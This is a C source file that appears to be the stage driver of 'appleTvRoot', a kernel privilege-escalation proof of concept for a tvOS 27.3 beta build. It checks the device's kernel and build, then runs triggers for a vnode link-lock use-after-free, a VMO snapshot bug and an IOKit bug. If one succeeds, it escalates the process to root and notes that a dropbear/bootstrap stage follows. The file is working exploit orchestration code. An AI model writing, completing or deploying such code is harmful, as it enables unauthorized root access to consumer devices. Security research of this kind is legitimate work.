/* runner.c - device check + stage driver for appleTvRoot */
#include "runner.h"
#include "krw.h"
#include "device_info.h"

#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <pthread.h>
#include <sys/sysctl.h>
#include <mach/mach.h>

static tvos_log_fn g_log = NULL;

void tvos_set_log(tvos_log_fn fn) { g_log = fn; }

void tvos_logf(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_log) g_log(buf);
    else fprintf(stderr, "%s\n", buf);
}

int tvos_check_device(void) {
    dev_t d;
    char machine[64] = {0}, osrel[64] = {0}, osver[64] = {0}, build[128] = {0};
    size_t l;

    l = sizeof(machine);  sysctlbyname("hw.machine", machine, &l, NULL, 0);
    l = sizeof(osrel);    sysctlbyname("kern.osrelease", osrel, &l, NULL, 0);
    l = sizeof(osver);    sysctlbyname("kern.osproductversion", osver, &l, NULL, 0);
    tvos_read_build(build, sizeof(build));

    tvos_logf("[dev] hw.machine      = %s", machine);
    tvos_logf("[dev] kern.osrelease  = %s (want Darwin 27.x)", osrel);
    tvos_logf("[dev] ProductVersion  = %s", osver);
    tvos_logf("[dev] ProductBuild    = %s (want 24K5286g)", build);
    tvos_logf("[dev] uid=%d euid=%d", getuid(), geteuid());

    if (strstr(osrel, "27.") == NULL) {
        tvos_logf("[!] not a Darwin 27 kernel - this PoC targets 27.3 beta 24K5286g");
        return -1;
    }
    if (strcmp(build, "24K5286g") != 0) {
        tvos_logf("[!] build mismatch: expected 24K5286g, got %s", build);
        tvos_logf("[!] continue anyway? the vnode link-lock UAF is fixed in release 24K312");
    }
    return 0;
}

int tvos_run(int mode) {
    tvos_logf("=== appleTvRoot - tvOS 27.3 beta (24K5286g) root stage ===");
    if (tvos_check_device() != 0) return -1;

    struct krw k;
    if (krw_init(&k) != 0)
        tvos_logf("[!] krw_init: no kernel pointer leaked yet - triggers will supply it");

    int r = -1;
    if (mode == MODE_VNODE)      r = trigger_vnode_link_lock(mode);
    else if (mode == MODE_VMO)   r = trigger_vmo_snapshot(mode);
    else if (mode == MODE_IOKIT) r = trigger_iokit(mode);
    else {
        r = trigger_vnode_link_lock(0);
        if (r) r = trigger_vmo_snapshot(0);
        if (r) r = trigger_iokit(0);
    }

    if (r == 0) {
        tvos_logf("[+] kernel primitive won - escalating to root");
        if (krw_root(&k) == 0) {
            tvos_logf("[+] uid=0 (root) on tvOS 27.3 beta");
            tvos_logf("[+] dropbear/bootstrap stage comes next");
            return 0;
        }
        tvos_logf("[-] root stage failed");
    }
    tvos_logf("[-] no trigger won (r=%d) - iterate heap grooming on device", r);
    return r;
}